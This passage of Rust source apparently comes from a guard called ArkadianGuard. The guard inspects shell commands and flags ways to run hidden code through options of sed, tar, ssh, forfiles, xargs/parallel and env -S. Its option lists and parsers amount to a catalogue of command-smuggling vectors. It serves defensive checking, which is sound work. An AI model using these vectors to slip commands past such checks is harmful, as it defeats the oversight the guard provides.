fn versioned_program(base: &str) -> Option<&'static str> {
    VERSIONED_PROGRAMS.iter().copied().find(|name| {
        let Some(rest) = base.strip_prefix(name) else {
            return false;
        };
        if name.starts_with("python") && PYTHON_BUILD_TAILS.contains(&rest) {
            return true;
        }
        let number = rest.trim_start_matches(['-', '_', '.']);
        let tail = number.trim_start_matches(|c: char| c.is_ascii_digit() || c == '.');
        let letters = tail.trim_start_matches(['-', '_']);
        tail.len() < number.len()
            && letters.len() <= LONGEST_VERSION_TAIL
            && letters.chars().all(|c| c.is_ascii_alphanumeric())
    })
}

fn names_r(text: &str) -> bool {
    if !holds_any(text, &['r', 'R']) {
        return false;
    }
    text.split(|c: char| c.is_whitespace() || SHELL_WORD_ENDS.contains(&c))
        .filter_map(|word| word.rsplit(['/', '\\']).next())
        .any(|file| {
            ["r", "r.exe", "!r"]
                .iter()
                .any(|name| name.eq_ignore_ascii_case(file))
        })
}

const RUN_WRAPPERS: &[&str] = &[
    "uv",
    "poetry",
    "conda",
    "mamba",
    "micromamba",
    "pdm",
    "pipx",
    "pipenv",
    "hatch",
    "rye",
    "pixi",
];

const UNREADABLE_DOLLAR_QUOTE: &str = "spells a program, a path or a folder with $'...' or $\"...\", which ArkadianGuard does not read";
const UNREADABLE_ENV_SPLIT: &str = "runs env -S with words that ArkadianGuard does not read";
const UNREADABLE_OPTION_COMMAND: &str = "runs a command that is written in an option or a script";
const UNREADABLE_XARGS: &str = "runs words that xargs reads from its input";

const DOLLAR_SPACES: &[char] = &['a', 'b', 'e', 'E', 'f', 'n', 'r', 't', 'v'];

fn dollar_escape_is_a_space(rest: impl Iterator<Item = char>) -> bool {
    let mut rest = rest.take(3);
    let Some(kind) = rest.next() else {
        return false;
    };
    let (first, base) = match kind {
        c if DOLLAR_SPACES.contains(&c) => return true,
        'x' => (0, 16),
        c => match c.to_digit(8) {
            Some(first) => (first, 8),
            None => return false,
        },
    };
    let code = rest
        .map_while(|c| c.to_digit(base))
        .fold(first, |code, digit| code * base + digit);
    (1..u32::from(b' ')).contains(&code)
}

const MAX_ENV_WORDS: usize = 64;

const MAX_ENV_SPLITS: usize = 8;

enum EnvSplits {
    Absent,
    Words(Vec<CommandWord>),
    Unreadable,
}

fn word_program(word: &CommandWord) -> String {
    word.windows_base()
        .filter(|name| names_a_known_program(name) || option_runner(name).is_some())
        .unwrap_or_else(|| base_program(word.text.trim_start_matches(['!', '@'])))
}

fn with_env_splits(words: &[CommandWord]) -> EnvSplits {
    let may_split = |word: &CommandWord| {
        word.raw.starts_with("--s") || (word.raw.starts_with('-') && word.raw.contains('S'))
    };
    let mut expanded: Option<Vec<CommandWord>> = None;
    let mut splits = 0;
    let mut at = 0;
    let mut last_split = words.iter().rposition(may_split);
    while last_split.is_some_and(|last| at < last) {
        let current = expanded.as_deref().unwrap_or(words);
        let word = &current[at];
        if word.separator || word_program(word) != "env" {
            at += 1;
            continue;
        }
        let options: Vec<&CommandWord> = current[at + 1..]
            .iter()
            .take_while(|next| !next.separator)
            .take(MAX_ENV_WORDS + 1)
            .collect();
        let tokens: Vec<(String, bool)> = std::iter::once("env".to_owned())
            .chain(options.iter().map(|option| option.raw.clone()))
            .map(|token| (token, false))
            .collect();
        let split_within = |end: usize| match env_next(&tokens[..end]) {
            Some(EnvNext::Split(split)) => Some((end, split)),
            _ => None,
        };
        let split =
            split_within(tokens.len()).and_then(|_| (2..=tokens.len()).find_map(split_within));
        let Some((end, split)) = split else {
            if options.len() > MAX_ENV_WORDS {
                return EnvSplits::Unreadable;
            }
            at += 1;
            continue;
        };
        splits += 1;
        let source = options[end - 2];
        if splits > MAX_ENV_SPLITS
            || source.last_escape.is_some()
            || source.dollar_quoted
            || source.exact.contains('\\')
            || split.iter().any(|(token, _)| token.starts_with('#'))
        {
            return EnvSplits::Unreadable;
        }
        let mut next = current[..=at].to_vec();
        next.extend(split.into_iter().skip(1).map(|(token, _)| CommandWord {
            text: token.clone(),
            raw: token.clone(),
            exact: token,
            ..CommandWord::default()
        }));
        next.extend_from_slice(&current[at + end..]);
        last_split = next.iter().rposition(may_split);
        expanded = Some(next);
    }
    expanded.map_or(EnvSplits::Absent, EnvSplits::Words)
}

#[derive(Clone, Copy)]
enum OptionRunner {
    Sed,
    Tar,
    Ssh,
    Forfiles,
    Xargs,
}

fn option_runner(program: &str) -> Option<OptionRunner> {
    match program {
        "sed" | "gsed" | "ssed" => Some(OptionRunner::Sed),
        "tar" | "gtar" | "bsdtar" => Some(OptionRunner::Tar),
        "ssh" | "autossh" | "scp" | "sftp" | "plink" | "pscp" | "psftp" | "tortoiseplink" => {
            Some(OptionRunner::Ssh)
        }
        "forfiles" => Some(OptionRunner::Forfiles),
        "xargs" | "gxargs" | "parallel" => Some(OptionRunner::Xargs),
        _ => None,
    }
}

fn may_name_an_option_runner(word: &CommandWord) -> bool {
    if word.last_escape.is_some() {
        return true;
    }
    if word.text.len() < SHORTEST_OPTION_RUNNER {
        return false;
    }
    let file = word.text.rsplit(['/', '\\']).next().unwrap_or_default();
    file.trim_start_matches(['!', '@'])
        .as_bytes()
        .first()
        .is_some_and(|first| b"sgtbapfx".contains(&first.to_ascii_lowercase()))
}

const SHORTEST_OPTION_RUNNER: usize = "sed".len();

const MAX_OPTION_RUNNERS: usize = 16;

fn runs_a_command_from_an_option(words: &[CommandWord]) -> Option<&'static str> {
    let mut runners = 0;
    for (at, word) in words.iter().enumerate() {
        if !word.separator && word.text.starts_with("TAR_OPTIONS=") {
            return Some(UNREADABLE_OPTION_COMMAND);
        }
        if word.separator || !may_name_an_option_runner(word) {
            continue;
        }
        let program = word_program(word);
        let Some(runner) = option_runner(&program) else {
            continue;
        };
        runners += 1;
        if runners > MAX_OPTION_RUNNERS {
            return Some(UNREADABLE_OPTION_COMMAND);
        }
        let rest = &words[at + 1..];
        let end = rest
            .iter()
            .position(|next| next.separator)
            .unwrap_or(rest.len());
        let args = &rest[..end];
        let hidden = rest.get(end).is_some_and(|next| next.text.starts_with('{'))
            || args.iter().any(is_an_unknown_variable);
        let runs = match runner {
            OptionRunner::Sed => hidden || sed_runs_a_command(args),
            OptionRunner::Tar => hidden || tar_runs_a_command(args),
            OptionRunner::Ssh => hidden || ssh_runs_a_command(&program, args),
            OptionRunner::Forfiles => hidden || forfiles_runs_a_command(args),
            OptionRunner::Xargs if xargs_runs_its_input(&program, words, at) => {
                return Some(UNREADABLE_XARGS);
            }
            OptionRunner::Xargs => false,
        };
        if runs {
            return Some(UNREADABLE_OPTION_COMMAND);
        }
    }
    None
}

fn is_an_unknown_variable(word: &CommandWord) -> bool {
    word.text
        .strip_prefix("${")
        .or_else(|| word.text.strip_prefix('$'))
        .is_some_and(|name| {
            name.starts_with(|c: char| c.is_ascii_alphabetic() || c == '_')
                && !GIT_TOOL_VARIABLES.contains(
                    &name
                        .split(|c| !identifier_char(c))
                        .next()
                        .unwrap_or_default(),
                )
        })
        && has_unknown_variable(&word.text)
}

const GIT_TOOL_VARIABLES: &[&str] = &["LOCAL", "REMOTE", "BASE", "MERGED"];

fn has_sh_expansion(word: &CommandWord) -> bool {
    has_substitution(&word.text)
        || variable_uses(&word.text)
            .iter()
            .any(|used| word.text[used.start..].starts_with('$'))
}

fn is_input_name(word: &str) -> bool {
    INPUT_NAMES.contains(&word.to_ascii_lowercase().as_str())
}

fn long_option_parts(long: &str) -> (&str, Option<&str>) {
    match long.split_once('=') {
        Some((name, value)) => (name, Some(value)),
        None => (long, None),
    }
}

#[derive(Default)]
struct SedScript {
    text: String,
    named: bool,
    unreadable: bool,
}

impl SedScript {
    fn add(&mut self, text: &str, word: &CommandWord) {
        self.unreadable |= has_sh_expansion(word) || word.dollar_quoted;
        self.text.push_str(text);
        self.text.push('\n');
    }

    fn take_option(&mut self, kind: char, glued: Option<&str>, word: &CommandWord) {
        let value = glued.unwrap_or(&word.exact);
        match kind {
            'e' => {
                self.named = true;
                self.add(value, word);
            }
            'f' => {
                self.named = true;
                self.unreadable |= is_input_name(value);
            }
            _ => {}
        }
    }
}

fn sed_runs_a_command(args: &[CommandWord]) -> bool {
    let mut script = SedScript::default();
    let mut positional: Vec<&CommandWord> = Vec::new();
    let mut options_open = true;
    let mut words = args.iter();
    while let Some(word) = words.next() {
        let text = word.exact.as_str();
        if !options_open || text.len() < 2 || !text.starts_with('-') {
            positional.push(word);
            continue;
        }
        if text == "--" {
            options_open = false;
            continue;
        }
        let (kind, glued) = if let Some(long) = text.strip_prefix("--") {
            let (name, glued) = long_option_parts(long);
            let Some(option) = ["expression", "file", "line-length"]
                .into_iter()
                .find(|option| option.starts_with(name))
            else {
                continue;
            };
            (option.chars().next().unwrap_or_default(), glued)
        } else {
            let Some(i) = text.find(['e', 'f', 'l', 'i']) else {
                continue;
            };
            let kind = text[i..].chars().next().unwrap_or_default();
            let glued = Some(&text[i + 1..]).filter(|value| !value.is_empty());
            if kind == 'i' {
                continue;
            }
            if kind == 'f' && glued.is_some() {
                return true;
            }
            (kind, glued)
        };
        let owner = if glued.is_some() {
            Some(word)
        } else {
            words.next()
        };
        if let Some(owner) = owner {
            script.take_option(kind, glued, owner);
        }
    }
    if !script.named {
        for word in positional {
            script.add(&word.exact, word);
            if !word.exact.is_empty() {
                break;
            }
        }
    }
    script.unreadable || sed_script_runs_a_command(&script.text)
}

fn sed_script_runs_a_command(script: &str) -> bool {
    let chars: Vec<char> = script.chars().collect();
    let readings = [true, false].map(|brackets| sed_commands_run(&chars, brackets));
    if readings.iter().all(Option::is_none) {
        return sed_script_may_run(&chars);
    }
    readings.contains(&Some(true))
}

fn sed_script_may_run(chars: &[char]) -> bool {
    chars.split(|c| !c.is_alphanumeric()).any(|run| {
        run.contains(&'e')
            && run
                .iter()
                .all(|c| c.is_ascii_digit() || "gpiImMe".contains(*c))
    })
}

const MAX_UNCLOSED_SETS: usize = 16;

fn sed_part_end(
    chars: &[char],
    from: usize,
    delimiter: char,
    brackets: bool,
    unclosed: &mut usize,
) -> Option<usize> {
    let mut brackets = brackets && delimiter != '[';
    let mut at = from;
    while let Some(&c) = chars.get(at) {
        if c == '\\' {
            at += 2;
        } else if c == delimiter {
            return Some(at + 1);
        } else if c == '[' && brackets {
            match sed_bracket_end(chars, at) {
                Some(end) => at = end,
                None => {
                    *unclosed += 1;
                    brackets = false;
                    at += 1;
                }
            }
        } else {
            at += 1;
        }
    }
    None
}

fn sed_bracket_end(chars: &[char], open: usize) -> Option<usize> {
    let mut at = open + 1;
    if chars.get(at) == Some(&'^') {
        at += 1;
    }
    if chars.get(at) == Some(&']') {
        at += 1;
    }
    let mut class: Option<char> = None;
    while let Some(&c) = chars.get(at) {
        match class {
            Some(sign) if c == sign && chars.get(at + 1) == Some(&']') => {
                class = None;
                at += 1;
            }
            Some(_) => {}
            None if c == ']' => return Some(at + 1),
            None if c == '[' && matches!(chars.get(at + 1), Some(':' | '.' | '=')) => {
                class = chars.get(at + 1).copied();
                at += 1;
            }
            None => {}
        }
        at += 1;
    }
    None
}

fn sed_text_end(chars: &[char], from: usize) -> usize {
    let mut at = from;
    while let Some(&c) = chars.get(at) {
        if c == '\n' {
            return at;
        }
        at += if c == '\\' { 2 } else { 1 };
    }
    chars.len()
}

fn sed_until(chars: &[char], from: usize, stop: impl Fn(char) -> bool) -> usize {
    let from = from.min(chars.len());
    chars[from..]
        .iter()
        .position(|&c| stop(c))
        .map_or(chars.len(), |length| from + length)
}

fn sed_commands_run(chars: &[char], brackets: bool) -> Option<bool> {
    let line_end = |c: char| c == '\n';
    let command_end = |c: char| c.is_whitespace() || matches!(c, ';' | '}' | '#');
    let mut at = 0;
    let mut unclosed = 0;
    while let Some(&c) = chars.get(at) {
        if unclosed > MAX_UNCLOSED_SETS {
            return Some(true);
        }
        at += 1;
        match c {
            _ if c.is_whitespace() || c.is_ascii_digit() => {}
            ';' | '{' | '}' | ',' | '+' | '~' | '$' | '!' => {}
            '/' | '\\' => {
                let delimiter = if c == '\\' {
                    at += 1;
                    *chars.get(at - 1)?
                } else {
                    c
                };
                at = sed_part_end(chars, at, delimiter, brackets, &mut unclosed)?;
                at = sed_until(chars, at, |c| !matches!(c, 'I' | 'M'));
            }
            'e' => return Some(true),
            's' | 'y' => {
                let delimiter = *chars.get(at)?;
                let sets = brackets && c == 's';
                at = sed_part_end(chars, at + 1, delimiter, sets, &mut unclosed)?;
                at = sed_part_end(chars, at, delimiter, false, &mut unclosed)?;
                let flags = at.min(chars.len());
                at = flags;
                if c == 's' {
                    at = sed_until(chars, at, |c| {
                        !(c.is_ascii_digit() || "gpiImMe".contains(c))
                    });
                }
                if chars[flags..at].contains(&'e') {
                    return Some(true);
                }
                if chars.get(at) == Some(&'w') {
                    at = sed_until(chars, at, line_end);
                } else if !chars.get(at).copied().is_none_or(command_end) {
                    return None;
                }
            }
            'a' | 'i' | 'c' => at = sed_text_end(chars, at),
            '#' | 'r' | 'R' | 'w' | 'W' => at = sed_until(chars, at, line_end),
            ':' | 'b' | 't' | 'T' | 'v' => {
                at = sed_until(chars, at, |c| !matches!(c, ' ' | '\t'));
                at = sed_until(chars, at, |c| c.is_whitespace() || c == ';');
            }
            _ if "=dDgGhHlLnNpPqQxzF".contains(c) => {}
            _ => return None,
        }
    }
    Some(false)
}

const TAR_COMMAND_OPTIONS: &[&str] = &[
    "checkpoint-action",
    "to-command",
    "use-compress-program",
    "rsh-command",
    "rmt-command",
    "info-script",
    "new-volume-script",
];

const TAR_VALUE_LETTERS: &str = "bCfgHKLNTVX";

const COMPRESSORS: &[&str] = &[
    "gzip", "pigz", "bzip2", "pbzip2", "lbzip2", "xz", "pixz", "zstd", "zstdmt", "lz4", "lzma",
    "lzip", "plzip", "lzop", "brotli",
];

fn is_plain_compressor(value: Option<&str>) -> bool {
    let mut words = value.unwrap_or_default().split_whitespace();
    words.next().is_some_and(|name| COMPRESSORS.contains(&name))
        && words.all(|word| {
            word.starts_with('-') && !word.contains(['$', '`', '/', '\\', '=', '\'', '"'])
        })
}

fn tar_runs_a_command(args: &[CommandWord]) -> bool {
    let value_at = |index: usize| args.get(index).map(|next| next.exact.as_str());
    args.iter().enumerate().any(|(at, word)| {
        let text = word.exact.as_str();
        if let Some(long) = text.strip_prefix("--") {
            let (name, glued) = long_option_parts(long);
            let runs = name.len() > 1
                && name != "checkpoint"
                && TAR_COMMAND_OPTIONS
                    .iter()
                    .any(|option| option.starts_with(name));
            return runs
                && !("use-compress-program".starts_with(name)
                    && is_plain_compressor(glued.or_else(|| value_at(at + 1))));
        }
        if let Some(letters) = text.strip_prefix('-') {
            let found = letters.find(|c| matches!(c, 'I' | 'F') || TAR_VALUE_LETTERS.contains(c));
            return found.is_some_and(|i| {
                let glued = Some(&letters[i + 1..]).filter(|value| !value.is_empty());
                match letters.as_bytes()[i] {
                    b'F' => true,
                    b'I' => !is_plain_compressor(glued.or_else(|| value_at(at + 1))),
                    _ => false,
                }
            });
        }
        let old_style = at == 0
            && text.contains(['c', 'x', 't', 'r', 'u', 'A', 'd'])
            && text.chars().all(|c| c.is_ascii_alphabetic());
        old_style
            && (text.contains('F')
                || text.find('I').is_some_and(|i| {
                    let before = text[..i]
                        .chars()
                        .filter(|c| TAR_VALUE_LETTERS.contains(*c))
                        .count();
                    !is_plain_compressor(value_at(1 + before))
                }))
    })
}

const SSH_COMMAND_OPTIONS: &[&str] = &["proxycommand", "localcommand", "knownhostscommand"];

const SSH_VALUE_LETTERS: &str = "BbcDEeFIiJLlmOoPpQRSWw";

fn ssh_option_runs_a_command(option: &str) -> bool {
    let option = option.trim_start_matches(|c: char| c.is_whitespace() || c == '"');
    let end = option
        .find(|c: char| c.is_whitespace() || matches!(c, '=' | '"'))
        .unwrap_or(option.len());
    let (name, value) = option.split_at(end);
    let value = value.trim_matches(|c: char| c.is_whitespace() || matches!(c, '=' | '"'));
    name.contains(['$', '`'])
        || (SSH_COMMAND_OPTIONS.contains(&name.to_ascii_lowercase().as_str())
            && !(value.is_empty() || value.eq_ignore_ascii_case("none")))
}

fn ssh_runs_a_command(program: &str, args: &[CommandWord]) -> bool {
    args.iter().enumerate().any(|(at, word)| {
        let Some(letters) = word.text.strip_prefix('-') else {
            return false;
        };
        if letters.eq_ignore_ascii_case("proxycmd") {
            return true;
        }
        let Some(i) = letters.find(|c| SSH_VALUE_LETTERS.contains(c)) else {
            return false;
        };
        let glued = &letters[i + 1..];
        match letters.as_bytes()[i] {
            b'o' if glued.is_empty() => args
                .get(at + 1)
                .is_some_and(|next| ssh_option_runs_a_command(&next.text)),
            b'o' => ssh_option_runs_a_command(glued),
            b'F' => !matches!(glued, "" | "/dev/null" | "none"),
            b'I' => !glued.is_empty(),
            b'S' => matches!(program, "scp" | "sftp"),
            _ => false,
        }
    })
}

fn forfiles_runs_a_command(args: &[CommandWord]) -> bool {
    args.iter().any(|word| {
        word.text.starts_with(['/', '-'])
            && word
                .text
                .trim_start_matches(['/', '-'])
                .starts_with(['c', 'C'])
    })
}

const XARGS_LONG_WITH_VALUE: &[&str] = &[
    "arg-file",
    "delimiter",
    "max-args",
    "max-chars",
    "max-procs",
    "process-slot-var",
];

const XARGS_LONG_THAT_RESHAPES: &[&str] = &["arg-file", "delimiter", "replace", "eof"];

const MAX_REPLACED_SIGNS: usize = 8;

const FILE_CHECKERS: &[&str] = &["prettier", "eslint"];

fn runs_its_arguments(program: &str) -> bool {
    (names_a_known_program(program) && !FILE_CHECKERS.contains(&program))
        || RUN_WRAPPERS.contains(&program)
        || SCRIPT_RUNNERS.contains(&program)
        || option_runner(program).is_some()
}

fn xargs_runs_its_input(name: &str, words: &[CommandWord], at: usize) -> bool {
    let mut reshaped = false;
    let mut replaced: Vec<&str> = Vec::new();
    let mut args = Vec::new();
    for word in &words[at + 1..] {
        if !word.separator {
            args.push(word);
        } else if matches!(word.text.as_str(), "{" | "}") {
            reshaped = true;
            if word.text == "{" {
                args.push(word);
            }
        } else {
            break;
        }
    }
    let mut left = args.iter().peekable();
    while let Some(word) = left.next_if(|word| word.raw.len() > 1 && word.raw.starts_with('-')) {
        let text = word.raw.as_str();
        if text == "--" {
            break;
        }
        if let Some(long) = text.strip_prefix("--") {
            let (option, glued) = long_option_parts(long);
            let names = |known: &&str| known.starts_with(option);
            reshaped |= XARGS_LONG_THAT_RESHAPES.iter().any(names);
            if "replace".starts_with(option) {
                replaced.push(glued.unwrap_or("{}"));
            }
            if glued.is_none() && XARGS_LONG_WITH_VALUE.iter().any(names) {
                left.next();
            }
            continue;
        }
        let Some(i) = text.find(|c| "ielIJnLPsdaEj".contains(c)) else {
            continue;
        };
        let letter = text[i..].chars().next().unwrap_or_default();
        let glued = Some(&text[i + 1..]).filter(|value| !value.is_empty());
        reshaped |= "IJidaEe".contains(letter);
        let value = if glued.is_some() || "iel".contains(letter) {
            glued
        } else {
            left.next().map(|next| next.raw.as_str())
        };
        if "iIJ".contains(letter) {
            replaced.push(value.unwrap_or("{}"));
        }
    }
    if replaced.len() > MAX_REPLACED_SIGNS {
        return true;
    }
    let input_marks = args.iter().any(|word| word.raw.starts_with(":::"));
    if name == "parallel" {
        replaced.push("{");
        reshaped |= input_marks || args.iter().any(|word| word.raw.contains('{'));
    }
    let ends_with_an_option = args
        .last()
        .is_some_and(|last| last.raw.len() > 1 && last.raw.starts_with('-'));
    let holds_input = |word: &str| {
        replaced
            .iter()
            .any(|sign| !sign.is_empty() && word.contains(sign))
    };
    let runs = match left.next() {
        None => reshaped || name == "parallel",
        Some(word) if word.raw.starts_with(":::") => true,
        Some(word) => {
            let program = word_program(word);
            let options: Vec<&str> = left.map(|next| next.raw.as_str()).collect();
            let subcommand = options.first().is_some_and(|next| !next.starts_with('-'));
            let input_is_only_arguments = if SHELLS_WITH_SCRIPT_OPTION.contains(&program.as_str()) {
                has_a_written_script(&options) && !options.iter().copied().any(holds_input)
            } else {
                let edits_git_files = || {
                    matches!(
                        option_runner(&program),
                        Some(OptionRunner::Sed | OptionRunner::Tar)
                    ) && options.iter().any(|option| !option.starts_with('-'))
                        && fed_by_git_file_names(words, at)
                };
                !reshaped
                    && (runs_a_quiet_package(&program, &options)
                        || (!ends_with_an_option
                            && (names_its_own_code(&program, &options) || edits_git_files())))
            };
            (runs_its_arguments(&program) && !input_is_only_arguments)
                || (name == "parallel" && reshaped && FOLDER_CHANGERS.contains(&program.as_str()))
                || (program == "git" && !subcommand)
                || holds_input(&word.raw)
        }
    };
    runs && (reshaped || ends_with_an_option || !fed_by_literal_words(words, at))
}

const SCRIPT_RUNNERS: &[&str] = &["tsx", "ts-node", "ts-node-esm", "vite-node", "zx", "jiti"];

fn runs_a_quiet_package(program: &str, options: &[&str]) -> bool {
    matches!(program, "npx" | "pnpx")
        && options.first().is_some_and(|package| {
            let tool = base_program(package.split('@').next().unwrap_or_default());
            !tool.is_empty() && !package.starts_with('-') && !runs_its_arguments(&tool)
        })
}

fn names_its_own_code(program: &str, options: &[&str]) -> bool {
    let program = versioned_program(program).unwrap_or(program);
    if !INPUT_CODE_PROGRAMS.contains(&program) || POWERSHELL_NAMES.contains(&program) {
        return false;
    }
    let mut code = InputCode::start(program);
    for option in options {
        code.read_word(option);
    }
    code.code_named && !options.is_empty() && !code.reads_input && !code.module_runner
}

fn has_a_written_script(shell_words: &[&str]) -> bool {
    matches!(shell_words, [option, script, ..]
        if short_options_with_c(option)
            && !option.contains(['o', 'O'])
            && !script.is_empty()
            && !script.starts_with(['-', '+']))
}

fn is_literal_word(word: &CommandWord) -> bool {
    !word.dollar_quoted
        && word.last_escape.is_none()
        && !word.raw.starts_with('-')
        && word
            .raw
            .chars()
            .all(|c| c.is_alphanumeric() || "/._-:~+,@".contains(c))
}

fn feeding_command(words: &[CommandWord], at: usize) -> Option<(&str, &[CommandWord])> {
    let pipe = at
        .checked_sub(1)
        .filter(|&pipe| words[pipe].separator && words[pipe].text == "|")?;
    let start = words[..pipe]
        .iter()
        .rposition(|word| word.separator)
        .map_or(0, |before| before + 1);
    let plain_start = start == 0
        || words[start - 1]
            .text
            .starts_with(['|', '&', ';', '(', '{', '\n', '\r']);
    let (feeder, args) = words[start..pipe].split_first()?;
    plain_start.then(|| (feeder.text.trim_start_matches(['!', '@']), args))
}

fn fed_by_literal_words(words: &[CommandWord], at: usize) -> bool {
    let Some((feeder, args)) = feeding_command(words, at) else {
        return false;
    };
    let literal = |args: &[CommandWord]| args.iter().all(is_literal_word);
    match (feeder, args.split_first()) {
        ("echo", Some((flag, rest))) if flag.raw == "-n" => literal(rest),
        ("echo", _) => literal(args),
        ("printf", Some((format, rest))) => match format.raw.as_str() {
            "%s\\n" | "%s\\0" | "%s " => literal(rest),
            "%s" => rest.len() < 2 && literal(rest),
            _ => rest.is_empty() && is_literal_word(format),
        },
        _ => false,
    }
}

fn fed_by_git_file_names(words: &[CommandWord], at: usize) -> bool {
    let Some(("git", [subcommand, args @ ..])) = feeding_command(words, at) else {
        return false;
    };
    let only_names = match subcommand.raw.as_str() {
        "ls-files" => true,
        "diff" => args.iter().any(|word| word.raw == "--name-only"),
        "grep" => args
            .iter()
            .any(|word| matches!(word.raw.as_str(), "-l" | "-lz" | "--files-with-matches")),
        _ => false,
    };
    only_names
        && args
            .iter()
            .all(|word| !(word.raw.starts_with("--") && word.raw.contains('=')))
}

fn names_a_known_program(name: &str) -> bool {
    INPUT_CODE_PROGRAMS.contains(&name)
        || INLINE_CODE_PROGRAMS.contains(&name)
        || PROGRAM_WRAPPERS.contains(&name)
        || LAUNCHERS.contains(&name)
        || is_shell_name(name)
        || versioned_program(name).is_some()
}

fn is_a_duration(word: &str) -> bool {
    let lower = word.trim_start_matches(['+', '-']).to_ascii_lowercase();
    let number = lower.strip_suffix(['s', 'm', 'h', 'd']).unwrap_or(&lower);
    matches!(number, "inf" | "infinity" | "nan")
        || (!number.is_empty()
            && number.bytes().any(|b| b.is_ascii_digit())
            && number
                .trim_start_matches('.')
                .starts_with(|c: char| c.is_ascii_digit()))
}

fn stands_before_a_program(wrapper: &str, word: &str) -> bool {
    match wrapper {
        "env" => word == "-",
        "timeout" => is_a_duration(word),
        _ => false,
    }
}

fn redirects_a_stream(word: Option<&CommandWord>) -> bool {
    word.is_some_and(|next| next.separator && next.text.starts_with(['<', '>']))
}

#[derive(Default)]
struct ReadingState {
    command_start: bool,
    program: String,
    previous: String,
    powershell: bool,
    shell: bool,
    cmd: bool,
    cmd_options: bool,
    cmd_open: bool,
    piped: bool,
    receiving: bool,
    feeder: String,
    here_text: bool,
    shell_word: bool,
    stream_shell: bool,
    script_run: bool,
    folder_next: bool,
    folder_run: bool,
    wrapped: bool,
    wrapper_value_next: bool,
    wrapper_positional: usize,
    wrapper_slash_options: bool,
    interpreter: String,
    interpreter_value_next: bool,
    interpreter_stop_next: bool,
    powershell_options: bool,
    powershell_value_next: bool,
    wrapper_name: String,
    run_wrapper: String,
    input_code: InputCode,
    redirect_target_next: bool,
    program_after_redirect: bool,
    stream_number_at_start: bool,
    script_first_next: bool,
    cdpath: bool,
    cdpath_folder_next: bool,
}

impl ReadingState {
    fn end_command(&mut self) {
        self.wrapped = false;
        self.wrapper_value_next = false;
        self.run_wrapper.clear();
        self.interpreter.clear();
        self.powershell_options = false;
        self.powershell_value_next = false;
    }

    fn read_run_wrapper(&mut self, lead: &str, base: &str, program_slot: bool) {
        if program_slot && RUN_WRAPPERS.contains(&base) {
            self.run_wrapper = base.to_owned();
        } else if lead == "run" && !self.run_wrapper.is_empty() {
            let wrapper = std::mem::take(&mut self.run_wrapper);
            self.start_wrapper(&wrapper);
        }
    }

    fn run_wrapper_reads_input(&self, lead: &str) -> bool {
        let module = if matches!(self.previous.as_str(), "-m" | "--module") {
            Some(lead)
        } else {
            lead.strip_prefix("--module=")
                .or_else(|| lead.strip_prefix("-m"))
        };
        RUN_WRAPPERS.contains(&self.wrapper_name.as_str())
            && (is_input_name(lead) || module.is_some_and(python_module_reads_input))
    }

    fn end_input_code(&mut self, separator: &str) -> bool {
        if separator.starts_with(['<', '>']) {
            self.program_after_redirect |= self.command_start || self.stream_number_at_start;
            self.redirect_target_next = true;
            self.stream_number_at_start = false;
            return false;
        }
        let braced = separator.starts_with('{') && !self.input_code.program.is_empty();
        let left_open = std::mem::take(&mut self.cmd_open);
        let reads = braced || left_open || self.input_code.takes_code_from_input();
        self.input_code = InputCode::default();
        self.redirect_target_next = false;
        self.program_after_redirect = false;
        self.stream_number_at_start = false;
        self.script_first_next = false;
        self.cdpath_folder_next = false;
        reads
    }

    fn read_input_code(
        &mut self,
        lead: &str,
        base: &str,
        wrapped_word: bool,
        next: Option<&CommandWord>,
    ) -> bool {
        let redirect_target = std::mem::take(&mut self.redirect_target_next);
        let stream_number = !lead.is_empty()
            && lead.bytes().all(|b| b.is_ascii_digit())
            && redirects_a_stream(next);
        if redirect_target || stream_number {
            self.stream_number_at_start |= stream_number && self.command_start;
            return false;
        }
        let after_redirect = std::mem::take(&mut self.program_after_redirect);
        let script_first = std::mem::take(&mut self.script_first_next);
        self.input_code.read_word(lead);
        let program_slot = self.command_start || wrapped_word || script_first || after_redirect;
        let only_looked_up = self.wrapper_name == "command" && self.previous == "-v";
        if self.cmd_open {
            match deciding_cmd_switch(lead) {
                Some('k') => return true,
                Some(_) => self.cmd_open = false,
                None => {}
            }
        }
        self.cmd_open |= program_slot && base == "cmd" && !only_looked_up;
        if !(program_slot && INPUT_CODE_PROGRAMS.contains(&base))
            || (self.wrapper_name == "command" && self.previous == "-v")
        {
            return false;
        }
        let reads = self.input_code.takes_code_from_input();
        self.input_code = InputCode::start(base);
        reads
    }

    fn start_wrapper(&mut self, base: &str) {
        self.wrapper_name = base.to_owned();
        self.wrapped = true;
        self.wrapper_value_next = false;
        self.wrapper_positional = usize::from(base == "flock" || base == "start");
        self.wrapper_slash_options = SLASH_OPTION_WRAPPERS.contains(&base);
    }

    fn without_environment<'t>(&self, lead: &'t str) -> &'t str {
        if self.wrapped && self.wrapper_name == "hatch" && !lead.starts_with('-') {
            return lead.split_once(':').map_or(lead, |(_, command)| command);
        }
        lead
    }

    fn reads_as_cmd_option(&mut self, lead: &str, program: &str) -> bool {
        if program == "cmd" {
            self.cmd_options = true;
            return false;
        }
        if !self.cmd_options {
            return false;
        }
        self.cmd_options = lead.starts_with('/');
        for switch in lead.split('/').skip(1) {
            match switch.as_bytes().first().map(u8::to_ascii_lowercase) {
                Some(b'k') => return self.cmd_options,
                Some(b'c' | b'r') => {
                    self.cmd_options = false;
                    return false;
                }
                _ => {}
            }
        }
        false
    }

    fn wrapper_waits_after(&mut self, lead: &str) -> bool {
        if self.wrapper_name == "hatch" && lead.starts_with('+') {
            return true;
        }
        let value = std::mem::take(&mut self.wrapper_value_next);
        let slash_option =
            self.wrapper_slash_options && lead.starts_with('/') && !lead[1..].contains(['/', '\\']);
        if (lead.len() > 1 && lead.starts_with('-')) || slash_option {
            self.wrapper_value_next = lead != "--" && !lead.contains(['=', ':']);
            return true;
        }
        if value
            || lead.is_empty()
            || lead.starts_with(|c: char| c.is_ascii_digit())
            || is_assignment(lead)
            || stands_before_a_program(&self.wrapper_name, lead)
        {
            return true;
        }
        if self.wrapper_positional > 0 {
            self.wrapper_positional -= 1;
            return true;
        }
        false
    }

    fn runs_inline_code(&mut self, lead: &str) -> bool {
        if self.interpreter.is_empty() {
            return false;
        }
        if inline_code_option(&self.interpreter, lead) {
            return true;
        }
        if ORDER_FREE_PROGRAMS.contains(&self.interpreter.as_str()) {
            return false;
        }
        let value = std::mem::take(&mut self.interpreter_value_next);
        if std::mem::take(&mut self.interpreter_stop_next) {
            self.interpreter.clear();
        } else if lead.len() > 1 && lead.starts_with('-') {
            self.interpreter_value_next = lead.len() == 2;
            self.interpreter_stop_next = lead == "-m";
        } else if !value {
            self.interpreter.clear();
